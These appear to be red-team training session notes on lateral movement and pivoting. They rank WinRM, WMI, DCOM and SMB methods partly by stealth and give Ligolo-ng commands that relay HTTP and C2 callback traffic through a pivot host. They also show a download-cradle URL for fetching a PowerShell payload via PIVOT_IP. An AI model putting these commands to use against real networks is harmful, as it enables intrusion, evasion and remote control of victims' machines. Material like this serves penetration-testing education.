# Session 7: Lateral Movement & Pivoting — Overview

## What We Built

| File | Purpose |
|------|---------|
| `lateral_movement_cheatsheet.md` | All lateral movement methods with copy-paste commands |
| `ligolo_ng_setup.md` | Complete Ligolo-ng pivoting guide (single + double pivot) |

## Key Takeaways

**Lateral Movement Priority:**
1. WinRM (port 5985) — best: interactive, captures output
2. WMI (port 135) — reliable, no output, stealthy
3. DCOM (port 135) — stealthy, less common parent process
4. SMB/SCM (port 445) — runs as SYSTEM, but noisy (service creation logs)

**Pivoting Rule:** Internal targets connect to the **PIVOT's IP**, never directly to Kali. Use Ligolo `listener_add` to forward traffic from pivot to Kali.

**Beacon Through Pivot:**
```
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80     # HTTP/cradle
listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443   # C2 callback
```
Then cradle URL uses pivot IP: `http://PIVOT_IP/ps_runner_cradle.ps1`
